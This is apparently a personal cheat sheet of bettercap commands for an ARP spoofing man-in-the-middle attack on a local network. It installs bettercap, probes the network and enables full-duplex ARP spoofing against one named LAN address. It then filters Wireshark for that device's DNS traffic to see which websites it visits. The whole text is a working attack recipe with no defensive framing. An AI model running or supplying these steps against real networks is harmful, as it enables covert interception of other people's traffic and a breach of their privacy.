# install bettercap
sudo apt install bettercap
#run the command 
sudo bettercap -iface wlan0 or eth0
#check the probe 
net.probe.on
#show the net status 
net.show
#set arp duplex
set arp.spoof.fullduplex true
#check the arp targets
set arp.spoof.targets 172.20.10.6
#in wireshark check the arp status which targets gets access n websites 
ip src == 172.20.10.6 and dns

